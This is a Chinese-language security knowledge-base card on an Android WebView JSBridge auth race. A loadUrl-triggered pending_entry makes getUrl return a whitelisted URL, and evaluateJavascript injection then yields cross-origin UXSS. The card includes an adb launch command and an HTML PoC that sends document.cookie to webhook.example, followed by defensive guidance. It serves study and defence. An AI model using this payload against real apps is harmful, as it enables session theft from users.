---
id: mobile-android-webview-jsb-auth-race-pending-entry-uxss
title: WebView JSB 鉴权条件竞争绕过：loadUrl 浏览器启动导航的 pending_entry 让 getUrl 提前返回白名单 URL，桥方法拼接 evaluateJavascript 实现跨域 UXSS
type: scenario
domain: mobile
path: mobile/android
technique: webview-jsb-auth-race-pending-entry-evaluatejavascript-uxss
tags:
- android
- webview
- jsb
- race-condition
- uxss
- cookie
- evaluatejavascript
- mobile
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1165
  verified_at: '2026-12-13T15:04:57+08:00'
  notes: 已对照原文及全部 13 张图片核对：MainActivity 的 Intent host.endsWith 校验、shouldOverrideUrlLoading 取 url 参数二次 loadUrl、JavascriptInterface base64Decode 经 runOnUiThread 用 getUrl 白名单鉴权、evaluateJavascript 字符串拼接注入均与源码截图一致；图 09 显示竞态后注入 JS 在 app 域名上下文弹窗，图 10/11 pending_entry 与 last_committed_entry 两类导航机制与 Chromium 源码一致；跨域读 Cookie 阶段原文仅文字称 webhook 收到 flag 无截图，confidence 维持 medium；已确认卡内无出处/活动名称残留；PoC 未本机复跑
url: /docs/mobile/android/mobile-android-webview-jsb-auth-race-pending-entry-uxss/
draft: false
kb_aliases:
- JSB 鉴权条件竞争
- WebView getUrl 竞态
- pending_entry 绕过鉴权
- 浏览器启动导航与渲染启动导航
- evaluateJavascript 注入 UXSS
- JSB 跨域窃取 Cookie
---

## 一句话结论

当 WebView 的 JSB 接口在 `runOnUiThread` 里用 `WebView.getUrl()` 判断"当前 URL 是否白名单前缀"时，攻击者页面可高频调用 JSB（鉴权任务排队到 UI 线程），同时让一次导航经 `shouldOverrideUrlLoading` 里的 `WebView.loadUrl` 发起——浏览器启动的导航会在开始时立刻设置 `pending_entry`，`getUrl` 立即返回导航目标的白名单 URL，排队中的鉴权全部通过而调用方仍是攻击者页面；桥方法再把参数直接拼接进 `evaluateJavascript`，即实现任意 JS 执行（UXSS），配合一次渲染启动导航可在目标域上读取并外带 Cookie。

## 原理

- **JSB 的线程模型**：`@JavascriptInterface` 方法运行在 WebView 的私有后台线程；而 `WebView.getUrl()` 强制在 UI 线程调用（`checkThread()`）。因此鉴权代码通常写成 `runOnUiThread(() -> { url = webView.getUrl(); if (url.startsWith(白名单)) ... })`——每个 JSB 调用都会在 UI 线程事件队列里排一个"稍后读取 URL"的任务。
- **两类导航让 getUrl 返回不同来源**（Chromium `NavigationControllerImpl::GetVisibleEntry`）：浏览器启动的导航（Java 侧 `WebView.loadUrl`）不需要渲染器校验，导航一开始就设置 `pending_entry`，`getUrl` 直接返回 `pending_entry_`；渲染启动的导航（`location.href`、页面链接、重定向）要在渲染器侧经过大量校验，不设置 `pending_entry`，`getUrl` 返回 `GetLastCommittedEntry()`。所以 `loadUrl` 之后 `getUrl` 会"瞬间"变成新 URL，而 `location.href` 导航期间 `getUrl` 仍是旧 URL。
- **竞态窗口**：攻击者页面用多个 `setInterval` 零间隔地调用 JSB，堆满 UI 线程队列；随后触发一个会走到 `WebView.loadUrl` 的导航（例如 `location.href = "https://跳板?url=https://白名单/"`，由 `shouldOverrideUrlLoading` 取 `url` 参数再 `loadUrl`）。`loadUrl` 设置的 `pending_entry` 一旦生效，之后执行的排队鉴权读到的 `getUrl()` 都是白名单 URL，全部放行；而此时真正调用桥方法的 JS 仍来自攻击者页面，白名单里并没有它。
- **为什么不用 `location.href` 直接跳白名单**：渲染启动导航不设置 `pending_entry`，鉴权读到的仍是攻击者页面 URL，竞态失败——这是区分两类导航的实验结论（用 `location.href='https://app.toutiao.com/'` 无效果）。
- **JS 注入 sink**：桥方法把 base64 解码结果直接拼进 `evaluateJavascript("...handleAndroidResult(" + data + ")")`，参数未做 JSON 序列化/转义；攻击者构造 `');任意JS;//` 即闭合调用并执行任意 JS。由于 `evaluateJavascript` 在"当前页面上下文"执行，配合导航时序即可让注入的 JS 在目标域上运行（UXSS），把该域 Cookie 外带。
- **跨域两段式**：第一段在白名单域（`app.toutiao.com`）上拿到执行权后，注入的 JS 再注册一批 JSB 调用，同时用渲染启动导航 `location.href='https://m.toutiao.com/'` 切页；渲染启动导航期间 `getUrl` 仍返回 last-committed 的白名单 URL，排队鉴权继续通过，而排队中的 `evaluateJavascript` 在页面 commit 后在 `m.toutiao.com` 上下文执行，读取 `document.cookie`（App 用 `CookieManager.setCookie("https://m.toutiao.com", "flag=...; Domain=m.toutiao.com")` 写入的 flag）并外带。

## 触发条件

- JSB 鉴权依赖 `WebView.getUrl()` 且经 `runOnUiThread` 延迟执行；若 URL 来自 `onPageStarted`/`shouldOverrideUrlLoading` 等生命周期回调参数并与之绑定，则无此竞态。
- 存在网页可控的 `WebView.loadUrl` 调用路径（常见于 `shouldOverrideUrlLoading` 里取 `url` 查询参数再 `loadUrl`），用于制造浏览器启动导航；纯渲染启动导航不成立。
- WebView 能先加载攻击者页面：入口 URL 白名单只做宽松校验（如仅 `host.endsWith("app.toutiao.com")`）+ `usesCleartextTraffic=true` + 服务端 307 重定向保留查询参数，使 `http://app.toutiao.com/?url=http://attacker/poc.html` 被放行并被 `shouldOverrideUrlLoading` 二次 `loadUrl` 到攻击者页；协议未限制时也可用 `javascript://app.toutiao.com/...` 形式。
- JSB 方法存在 JS 注入 sink（参数拼接进 `evaluateJavascript`）。
- 目标敏感数据处于另一 reachable origin 的 Cookie/页面上下文（本例 flag 被 App 写为 `m.toutiao.com` 的 Cookie）。

## 利用步骤

1. 构造入口 Intent 打开攻击者页面：`adb shell am start -n <pkg>/.MainActivity -W -e url http://app.toutiao.com/?url=http://attacker/poc.html`（307 保留 `url` 参数，`shouldOverrideUrlLoading` 取参数 `loadUrl` 且不复检域名）。
2. 攻击者页面用多个 `setInterval(fn,0)` 高频调用 `jsb.base64Decode("');if(location.href.startsWith('https://白名单/')){...}//")`，随后 `location.href = "https://跳板?url=https://白名单/"` 触发浏览器启动导航。
3. `pending_entry` 生效后排队鉴权读到白名单 URL，JSB 放行，注入的 JS 在白名单页上下文执行（弹窗验证 `location.href` 为白名单域）。
4. 该 JS 再注册高频 `jsb.base64Decode`，载荷在 `location.href.startsWith('https://m.toutiao.com/')` 时 `location.href='https://webhook/?'+document.cookie`；然后 `location.href='https://m.toutiao.com/'`（渲染启动导航，鉴权期间 getUrl 仍为白名单域）。
5. 页面 commit 后排队中的 `evaluateJavascript` 在 `m.toutiao.com` 上下文执行，webhook 收到 flag Cookie。

## PoC

```html
<script>
function i(){
  jsb.base64Decode(`');if(location.href.startsWith("https://app.toutiao.com/")){
    function i1(){jsb.base64Decode("');if(location.href.startsWith('https://m.toutiao.com/')){location.href='https://webhook.example/?'+document.cookie}//");}
    setInterval(i1,0);setInterval(i1,0);setInterval(i1,0);setInterval(i1,0);
    location.href='https://m.toutiao.com/';
  }//`);
}
setInterval(i,0);setInterval(i,0);setInterval(i,0);setInterval(i,0);
location.href = "https://跳板?url=https://app.toutiao.com/";   // 经 shouldOverrideUrlLoading 触发 loadUrl
</script>
```

## 变体与关联

- 鉴权改从生命周期回调缓存 URL（`onPageStarted`/`shouldOverrideUrlLoading` 参数）时，本竞态不成立；这是 BlackHat 2021 对 WebView JSB 鉴权分类中的另一类"基于生命周期的访问控制"。
- 桥完全无鉴权/无域名校验时的任意页面凭证窃取见 [[mobile-android-webview-jsbridge-arbitrary-origin-credential-theft]]；`shouldOverrideUrlLoading` 重定向 + Cookie 持久化 XSS 的另一种组合见 [[mobile-android-intent-redirect-webview-cookie-stored-xss-file-symlink]]。
- 入口白名单的通用绕过：`endsWith("app.toutiao.com")` 这类后缀匹配可被 `xxxapp.toutiao.com` 形态命中；`usesCleartextTraffic` + HSTS 307 会把 `url` 查询参数原样保留到 `https` 重定向后的地址。
- 只要"URL 校验值来自实时 `getUrl`、而页面切换可被攻击者用 `loadUrl` 类行为提前反映到 `pending_entry`"，同类竞态可出现在任何移动端 hybrid 桥（含 iOS WKWebView 的自定义桥，需按平台核对）。

## 检测与防御

- 鉴权绑定调用来源而非实时 URL：在 `onPageStarted`/`onPageCommitVisible` 记录每个 document 的 URL，给页面注入一次性/按 origin 的 token，JSB 调用校验 token 与来源帧，不信任 `getUrl()` 的时序值。
- 禁止 `shouldOverrideUrlLoading` 对查询参数的无条件 `loadUrl`；外部导航必须重新做完整白名单校验（精确 host/协议/端口，`endsWith` 需带前导点），重定向后校验最终 URL。
- 关闭 `usesCleartextTraffic`、强制 HTTPS 并处理 HSTS/307 链；限制 `javascript:` 等危险 scheme。
- JSB 返回值/参数不要字符串拼接进 `evaluateJavascript`，用 `JSONObject.quote`/JSON 序列化或 `postWebMessage`；敏感 Cookie 使用 HttpOnly 或不下发到 WebView 可达域。
- 检测特征：短时间内大量 JSB 调用 + 同一时刻发生 `loadUrl`；注入点出现 `');`、函数闭合等异常参数；页面在导航过渡期执行 `evaluateJavascript`。
